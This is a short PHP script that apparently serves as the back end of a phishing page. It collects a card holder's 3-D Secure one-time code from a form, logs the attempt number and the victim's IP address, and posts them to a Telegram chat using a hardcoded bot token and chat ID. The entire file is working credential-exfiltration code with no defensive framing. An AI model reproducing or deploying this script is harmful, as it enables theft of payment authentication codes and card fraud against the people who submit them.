<?php

// =======================
// Telegram Config
// =======================
$token = "8706197653:AAEAg1pD-ahto2PueUQuTCkXT9z8NtAGMR0";
$chat_id = "-5377822815";

// =======================
// Get OTP Code
// =======================
$otp_code = htmlspecialchars($_POST['otp_code'] ?? '');

// =======================
// Get IP Address
// =======================
$ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';

// =======================
// Start Session
// =======================
session_start();

if (!isset($_SESSION['otp_attempt'])) {
    $_SESSION['otp_attempt'] = 1;
} else {
    $_SESSION['otp_attempt']++;
}

$attempt = $_SESSION['otp_attempt'];

// =======================
// Telegram Message
// =======================
$message  = "🔐 3.D Secure Code\n";
$message .= "✅ Code $attempt\n";
$message .= "🔢 $otp_code\n";
$message .= "🌐 IP Address: $ip";

// =======================
// Send To Telegram
// =======================
$url = "https://api.telegram.org/bot$token/sendMessage";

$data = [
    'chat_id' => $chat_id,
    'text' => $message,
    'disable_web_page_preview' => true
];

// =======================
// HTTP Request
// =======================
$options = [
    'http' => [
        'method'  => 'POST',
        'header'  => 'Content-Type: application/x-www-form-urlencoded',
        'content' => http_build_query($data)
    ]
];

$context = stream_context_create($options);

$response = file_get_contents($url, false, $context);

// =======================
// Response
// =======================
if ($response !== false) {
    http_response_code(200);
} else {
    http_response_code(500);
}

?>